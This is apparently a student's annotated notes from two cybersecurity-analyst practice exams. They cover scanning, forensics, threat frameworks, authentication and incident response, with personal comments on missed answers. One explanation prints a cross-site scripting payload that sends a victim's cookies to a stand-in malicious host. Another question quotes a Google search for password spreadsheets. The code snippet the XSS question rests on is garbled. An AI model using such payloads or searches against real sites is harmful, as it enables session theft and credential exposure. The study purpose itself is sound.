# Practice Test 1
* Which of the following scan types are useful for probing firewall rules?
  * TCP ACK
    * *TCP ACK scans can be used to determine what services are allowed through a firewall. An ACK scan sends TCP packets with only the ACK bit set. Whether ports are open or closed, the target is required to respond with an RST packet.*
* You want to conduct an SYN scan, but you don't have raw socket privileges on your workstation. Which of the following commands should you use to conduct the SYN scan from your workstation?
  * nmap -sT
    * *The nmap TCP connect scan (-sT) is used when the SYN scan (-sS) is not an option. You should use the -sT flag when you do not have raw packet privileges on your workstation or if you are scanning an IPv6 network. This flag tells nmap to establish a connection with the target machine by issuing the connect system call instead of directly using an SYN scan.*
* Despite applying a critical patch for remote code execution, a vulnerability scan still flags the servers as vulnerable. Your scan configurations are correct. What could be the cause? (ChatGPT summarized question)
  * The vulnerability assessment scan is returning a false positive
  * This critical patch did not remediate the vulnerability (missed)
    * *There are two reasonable choices presented: (1) the vulnerability assessment scan is returning a false positive, or (2) this critical patch did not remediate the vulnerability. It is impossible to know which is based on the description in the question. If the patch was installed successfully, as the question states, then it is possible that the critical patch was coded incorrectly and did not actually remediate the vulnerability.*
      * I personally don't like the answer to this question because it is not on the analyst to 
* An adversary compromises a web server in your network using a zero-day exploit and then uses it as a command and control (C2) server for further attacks. Which stage of the MITRE ATT&CK framework does the use of a C2 server illustrate?
  * Command and Control
    * *In the MITRE ATT&CK framework, Command and Control is a stage that describes how an adversary communicates with systems under their control within a target network.*
* Rory is about to conduct forensics on a virtual machine. Which of the following processes should be used to ensure that all of the data is acquired forensically?
  * Suspend the machine and copy the contents of the directory it resides in
    * *The best option is to suspend the machine and copy the directory contents as long as you ensure you protect the integrity of the files by conducting a hash on them before and after copying the files. This procedure will store the virtual machine's RAM and disk contents. Since a virtual machine stores all of its data in a single file/folder on a host's hard drive, you can copy the entire virtual hard drive by copying the file/folder from the host operating system.*
* The management at Steven’s work is concerned about rogue devices being attached to the network. Which of the following solutions would quickly provide the most accurate information that Steve could use to identify rogue devices on a wired network?
  * Router and switch-based MAC address reporting
    * *The best option is MAC address reporting from a source device like a router or a switch.*
      * I originally picked SCCM because I didn't know what it meant
* A penetration tester is conducting an assessment of a wireless network that is secure using WPA2 Enterprise encryption. Which of the following are major differences between conducting reconnaissance of a wireless network versus a wired network?
  * Encryption (missed)
  * Physical accessibility
    * *Most wireless networks utilize end-to-end encryption, whereas wired networks do not. Physical accessibility is another major difference between wireless and wired networks since wireless networks can be accessed from a distance using powerful antennas. Authentication, MAC filtering, and network access control (NAC) can be implemented equally on wired and wireless networks. Port security is only applicable to wired networks.*
* A cybersecurity analyst is analyzing an employee's workstation that is acting abnormally. The analyst runs the netstat command and reviews the following output:
```
Proto       Local Address           Foreign Address         State

TCP         0.0.0.0:53                   0.0.0.0:0                       LISTENING

TCP         0.0.0.0:135                 0.0.0.0:0                       LISTENING

TCP         0.0.0.0:445                0.0.0.0:0                        LISTENING

TCP         0.0.0.0:5357              0.0.0.0:0                        LISTENING

TCP         192.168.1.4:53            91.198.117.247:443       CLOSE_WAIT

TCP         192.168.1.4:59393     74.125.224.39:443      ESTABLISHED

TCP         192.168.1.4:59515      208.50.77.89:80         ESTABLISHED

TCP         192.168.1.4:59518      69.171.227.67:443       ESTABLISHED

TCP         192.168.1.4:59522     96.16.53.227:443        ESTABLISHED

TCP         192.168.1.4:59523     96.16.53.227:443        ESTABLISHED

TCP         192.168.1.4:53 208.   71.44.30:80                  ESTABLISHED

TCP         192.168.1.4:59538     74.125.224.98:80        ESTABLISHED

TCP         192.168.1.4:59539     74.125.224.98:80        ESTABLISHED

```
* Based on this output, which of the following entries is suspicious? (SELECT THREE)
  * TCP 192.168.1.4:53     91.198.117.247:443     CLOSE_WAIT (missed)
  * TCP     192.168.1.4:53     208.71.44.30:80     ESTABLISHED
  * TCP     0.0.0.0:53     0.0.0.0:0     LISTENING
    * *While we cannot be certain that any malicious activity is ongoing based solely on this netstat output, the three entries concerning port 53 are suspicious and should be further investigated.*
* Which of the following are valid concerns when migrating to a serverless architecture?
  * Dependency on the cloud service provider
  * Protection of endpoint security (missed) 
  * Limited disaster recovery options
    * *Serverless is a modern design pattern for service delivery. With serverless, all the architecture is hosted within a cloud, but unlike “traditional” virtual private cloud (VPC) offerings, services such as authentication, web applications, and communications aren’t developed and managed as applications running on servers located within the cloud. Instead, the applications are developed as functions and microservices, each interacting with other functions to facilitate client requests. There is a heavy dependency on the cloud service provider in a serverless architecture system since all of the back-end infrastructure's patching and management functions are done by them. An organization using such an architecture would still need to prevent compromise of the user endpoints, though the cloud service provider does not manage these. Another concern with serverless architectures is that there are limited options for disaster recovery if service provisioning fails. Patching of backend infrastructure is eliminated because the infrastructure is eliminated with serverless architectures. Once migration is complete, there are no physical servers to manage, which reduces the workload on your system administration teams.*
* To increase your security, you are determined to prevent piggybacking. What technique should you implement first?
  * Install a mantrap at the entrance
    * *A mantrap is a device that only allows a single person to enter per authentication.*
      * I didn't like this answer because it asked specifically what to do *first*. The quickest and easiest option was clearly to require all employee's to wear a badge. However, I understand that it does not necessarily prevent piggybacking like a mantrap does.
* An analyst's vulnerability scanner did not have the latest set of signatures installed. Due to this, several unpatched servers may have vulnerabilities that were undetected by their scanner. You have directed the analyst to update their vulnerability scanner with the latest signatures at least 24 hours before conducting any scans. However, the results of their scans still appear to be the same. Which of the following logical controls should you use to address this situation?
  * Create a script to automatically update the signatures every 24 hours
    * *Since the analyst appears not to be installing the latest vulnerability signatures according to your instructions, it would be best to create a script and automate the process to eliminate human error.*
* You have been asked to conduct a forensic disk image on an internal 500 GB hard drive. You connect a write blocker to the drive and begin to image it using dd to copy the contents to an external 500 GB USB hard drive. Before completing the image, the tool reports that the imaging failed. Which of the following is most likely the reason for the image failure?
  * There are bad sectors on the destination drive
    * *If you have verified that the source and the target media are both the same size, then a failure has likely occurred due to bad media on the source drive or some bad sectors on the destination drive.*
* During your annual cybersecurity awareness training in your company, the instructor states that employees should be careful about what information they post on social media. According to the instructor, if you post too much personal information on social media, such as your name, birthday, hometown, and other personal details, it is much easier for an attacker to conduct which type of attack to break your passwords?
  * Cognitive password attack
    * *A cognitive password is a form of knowledge-based authentication that requires a user to answer a question, presumably something they intrinsically know, to verify their identity.*
* After a major ransomware attack on your organization, a comprehensive review process is initiated. This review involves dissecting the incident to identify what went wrong, what went well, and what steps can be taken to prevent such an event from happening again in the future. What is the term used for this critical part of the post-incident phase?
  * Lessons learned
    * *I picked root cause analysis. The lessons learned process involves a thorough review of an incident, with the goal of improving future incident responses by identifying what was done well and what needs to be improved. Root cause analysis seeks to identify the origin of an incident, but does not involve a broad review of the incident response process with the aim of improving future responses.*
* Which of the following technologies could be used to ensure that users who log in to a network are physically in the same building as the network they are attempting to authenticate on?
  * NAC (missed)
  * GPS location
    * *Geo-IP, or geolocation and country lookup of a host-based on its IP address, would identify the country of origin of the user, but not whether they are within the building's confines. Network Access Control is used to identify an endpoint's characteristics when conducting network authentication. The GPS location of the device will provide the longitude and latitude of the user, which could be compared against the GPS coordinates of the building.*
* Which of the following authentication protocols was developed by Cisco to provide authentication, authorization, and accounting services?
  * TACACS+
    * *Idk why I picked RADIUS tbh*
* Which of the following would an adversary do during the 'exploitation phase' of the Lockheed Martin kill chain? 
  * Wait for a malicious email attachment to be opened (missed)
  * Take advantage of a software, hardware, or human vulnerability
  * Wait for a user to click on a malicious link (missed)
    * *Activities taken during the exploitation phase are conducted against the target's system.  Taking advantage of or exploiting an accessible vulnerability, waiting for a malicious email attached to be opened, or waiting for a user to click on a malicious link is all part of the exploitation phase. The installation of a web shell, backdoor, or implant is all performed during the installation phase. Selecting a backdoor implant and appropriate command and control infrastructure occurs during the weaponization phase.*
* The 2014 Heartbleed bug was a serious vulnerability in OpenSSL. Which OpenSSL version was released to fix the Heartbleed bug
  * OpenSSL 1.0.1g
    * *What a dumb question*
* What remediation strategies are the MOST effective in reducing the risk to an embedded ICS from a network-based compromise?
  * Disabling unused services (missed)
  * Segmentation
    * *Segmentation is the best method to reduce the risk to an embedded ICS system from a network-based compromise. Additionally, you could disable unused services to reduce the footprint of the embedded ICS. A NIDS would not reduce the risk of attack succeeding since it can only detect it.*
* You are conducting static analysis of an application's source code and see the following:
```
(String) page += "";
```
* Based on this code snippet, which of the following security flaws exists in this application?
  * Improper input validation
    * *Based on this code snippet, the application is not utilizing input validation. This would allow a malicious user to conduct an XSS (cross-site scripting) attack. For example, an attacker could input the following for a value of “ID”: 
`'>document.location= ‘http://www.malicious-website.com/cgi-bin/cookie.cgi? Foo='+document.cookie'`*

# Practice Test 2 

* A cybersecurity analyst is reviewing the logs of a proxy server and saw the following URL,
```
https://www.google.com/search?q=password+filetype%3Axls+site%3Adiontraining.com&pws=0&filter=p.
```
* Which of the following is true about the results of this search? (SELECT THREE)
  * Personalization is turned off (missed)
  * Returns only files hosted at diontraining.com
  * Returns only Microsoft Excel spreadsheets
    * *The above example searches for files with the name "password" in them (q=password) and (+) have a filetype equal to xls (filetype%3Axls, %3A is the hex-code for ':') and (+) limits the results to files hosted on diontraining.com (site%3Adiontraining.com) and (&) disables personalization (pws=0) and (&) deactivates the directory filtering function (filter=p).*

* Consider the following data:
```
-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-

{    "id": "bundle--cf20f99b-3ed2-4a9f-b4f1-d660a7fc8241",   

"objects": [       

{           

"aliases": [               

"Comment Crew",               

"Comment Group",               

"Shady Rat"            ],           

"created": "2015-05-15T09:00:00.000Z",           

"description": "APT1 is a single organization of operators that has conducted a cyber espionage campaign against a broad range of victims since at least 2006.",           

"first_seen": "2006-06-01T00:00:00.000Z",           

"id": "intrusion-set--da1065ce-972c-4605-8755-9cd1074e3b5a",           

"modified": "2015-05-15T09:00:00.000Z",           

"name": "APT1",           

"object_marking_refs": [               

"marking-definition--3444e29e-2aa6-46f7-a01c-1c174820fa67"           

],           

"primary_motivation": "organizational-gain",           

"resource_level": "government",           

"spec_version": "2.1",           

"type": "intrusion-set"       

},       

{           

"aliases": [               

"Greenfield",               

"JackWang",               

"Wang Dong"            ],

-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-
```
* Which of the following best describes the data presented above?
  * A JSON excerpt that describes an APT using the Structured Threat Information eXpression (STIX) format
    * *The excerpt is a JSON object used by the STIX protocol to convey threat information.*
      * I thought it was XML for some reason


* What should a vulnerability report include if a cybersecurity analyst wants it to accurately reflect the assets scanned?
  * Virtual hosts
    * *Vulnerability reports should include both the physical hosts and the virtual hosts on the target network. A common mistake of new cybersecurity analysts is to include physical hosts, thereby missing many network assets. *

* A cybersecurity analyst just finished conducting an initial vulnerability scan and is reviewing their results. To avoid wasting time on results that are not really a vulnerability, the analyst wants to remove any false positives before remediating the findings. Which of the following is an indicator that something in their results would be a false positive?
  * Items classified by the system as Low or as For Informational Purposes Only
    * *When conducting a vulnerability scan, it is common for the report to include some findings that are classified as “low” priority or “for informational purposes only.” These are most likely false positives and can be ignored by the analyst when starting their remediation efforts.*
      * I thought the answer was regarding out-of-date compliance plug-ins. But maybe **compliance** plug-ins don't really matter?

* Which of the following tools would you use to audit a multi-cloud environment?
  * ScoutSuite
    * *ScoutSuite is used to audit instances and policies created on multi-cloud platforms. Prowler is a cloud auditing tool, but it can only be used on AWS. Pacu is an exploitation framework that is used to test the security configurations of an AWS account. OpenVAS is a general-purpose vulnerability scanner but does not deal with cloud-specific issues.*

* Which analysis framework provides a graphical depiction of the attacker's approach relative to a kill chain?
  * Diamond Model of Intrusion Analysis
    * *The Diamond Model provides an excellent methodology for communicating cyber events and allowing analysts to derive mitigation strategies implicitly. The Diamond Model is constructed around a graphical representation of an attacker's behavior. The MITRE ATT&CK framework provides explicit pseudo-code examples for detecting or mitigating a given threat within a network and ties specific behaviors back to individual actors. The Lockheed Martin cyber kill chain provides a general life cycle description of how attacks occur but do not deal with the specifics of how to mitigate.*

* Which of the following secure coding best practices ensures a character like  < is translated into the < string when writing to an HTML page?
  * Output encoding
    * *Output encoding involves translating special characters into some different but equivalent form that is no longer dangerous in the target interpreter, for example, translating the < character into the < string when writing to an HTML page. Input validation is performed to ensure only properly formed data is entering the workflow in an information system, preventing malformed data from persisting in the database and triggering the malfunction of various downstream components.*

* Which of the following technologies is NOT a shared authentication protocol?
  * LDAP
    * *LDAP can be used for single sign-on but is not a shared authentication protocol. OpenID, OAuth, and Facebook Connect are all shared authentication protocols.*

* What technology is NOT PKI x.509 compliant and cannot be used in various secure functions?
  * Blowfish
    * *AES, PKCS, and SSL/TLS are all compatible with x.509 and can be used in a wide variety of functions and purposes. AES is used for symmetric encryption. PKCS is used as a digital signature algorithm. SSL/TLS is used for secure key exchange.*

* Dion Consulting Group has recently received a contract to develop a networked control system for a self-driving car. The company's CIO is concerned about the liability of a security vulnerability being exploited that may result in the death of a passenger or an innocent bystander. Which of the following methodologies would provide the single greatest mitigation if successfully implemented?
  * Formal methods of verification
    * *Formal verification methods use a mathematical model of the inputs and outputs of a system to prove that the system works as specified in all cases. Given the level of certainty achieved through formal verification methods, this approach provides the single greatest mitigation against this threat. Formal methods are designed for use in critical software in which corner cases must be eliminated. For example, what should the car do if a child jumps out in front of it, and the only way to avoid the child is to swear off the road (which might kill the driver)? This is a classic corner case that needs to be considered for a self-driving car. User acceptance testing (UAT) is a beta phase of software testing. When the developers have tested the software, it is installed to a limited set of users who follow test schemes and report findings.*

* From which entity does a User Agent request a resource during a SAML transaction?
  * Service provider (SP)
    * *Security assertions markup language (SAML) is an XML-based framework for exchanging security-related information such as user authentication, entitlement, and attributes. SAML is often used in conjunction with SOAP. SAML is a solution for providing single sign-on (SSO) and federated identity management. It allows a service provider (SP) to establish a trust relationship with an identity provider (IdP) so that the SP can trust the identity of a user (the principal) without the user having to authenticate directly with the SP. The principal's User Agent (typically a browser) requests a resource from the service provider (SP). The resource host can also be referred to as the relying party (RP). If the user agent does not already have a valid session, the SP redirects the user agent to the identity provider (IdP). The IdP requests the principal's credentials if not already signed in and, if correct, provides a SAML response containing one or more assertions. The SP verifies the signature(s) and (if accepted) establishes a session and provides access to the resource.*

* You are creating a script to filter some logs so that you can detect any suspected malware beaconing. Which of the following is NOT a typical means of identifying a malware beacons behavior on the network?
  * The beacon's protocol
    * *The beacon's protocol is not typically a means of identifying a malware beacon. A beacon can be sent over numerous protocols, including ICMP, DNS, HTTP, and numerous others. Unless you specifically knew the protocol being used by the suspected beacon, filtering out beacons by the protocol seen in the logs could lead you to eliminate malicious behavior prematurely. Other factors like the beacon's persistence (if it remains after a reboot of the system) and the beacon's interval (how much time elapses between beaconing)are much better indicators for fingerprinting a malicious beacon.*

* Alexa is an analyst for a large bank that has offices in multiple states. She wants to create an alert to detect if an employee from one bank office logs into a workstation located at an office in another state. What type of detection and analysis is Alexa configuring?
  * Behavior
    * *This is an example of behavior-based detection. Behavior-based detection (or statistical- or profile-based detection) means that the engine is trained to recognize baseline traffic or expected events associated with a user account or network device. Anything that deviates from this baseline (outside a defined level of tolerance) generates an alert. The heuristic analysis determines whether several observed data points constitute an indicator and whether related indicators make up an incident depend on a good understanding of the relationship between the observed indicators. *

* Shawn needs to boot a system to remediate it. The system was compromised by an attack and had a malicious program installed by creating a RunOnce key in the registry. What can Shawn do to boot the computer and prevent the RunOnce from executing the malicious program listed in the registry key?
  * Boot with Safe Mode
    * *When booting in Safe Mode, Run and RunOnce are ignored by the Windows system. The Registry's autorun entries are often targeted because they're not always visible to the average user. In modern Windows systems, there are two types of autorun keys: Run, which initializes its values asynchronously, and RunOnce, which initializes its values in order. By default, these keys are ignored when the computer is started in Safe Mode. The value name of RunOnce keys can be prefixed with an asterisk (*) to force the program to run even in Safe mode.*


* Following an incident, the incident response team has generated many recommendations for additional controls and items to be purchased to prevent future recurrences. Which of the following approaches best describes what the organization should do next?
  * Submit a prioritized list with all of the recommendations for review, procurement, and installation
    * *Since an incident has just occurred, it is important to act swiftly to prevent a reoccurrence. The organization should still take a defined and deliberate approach to choosing the proper controls and risk mitigations. Therefore, execution through a rational business management process is the best approach, including creating a prioritized list of recommendations. Once this list has been created, the organization can conduct a cost/benefit analysis of each recommendation and determine which controls and items will be implemented in the network-based upon resource availability in terms of time, person-hours, and money.*
      * I thought a cost-benefit analysis would come first, but I was wrong.



* The 2017 WannaCry ransomware attack exploited a specific vulnerability in Microsoft's implementation of the SMB protocol, impacting thousands of computers worldwide. Which of the following patches, if applied timely, could have prevented this large-scale compromise?
  * MS17-010
    * *This patch, released by Microsoft, specifically addressed the EternalBlue vulnerability, the exploitation of which led to the global WannaCry ransomware attack. MS16-120 addressed a different set of vulnerabilities in Microsoft Graphics Components and was not designed to patch the specific SMB flaw exploited by WannaCry. This security update resolved vulnerabilities in Microsoft Windows, not related to the SMB protocol targeted by the EternalBlue exploit, which was the driving force behind WannaCry. While MS17-011 was a crucial patch for a different vulnerability within Microsoft Uniscribe, it had no effect on the vulnerability exploited by EternalBlue.*
      * I chose MS16-011, what a dumb question



<!--

* 
  * 
    * **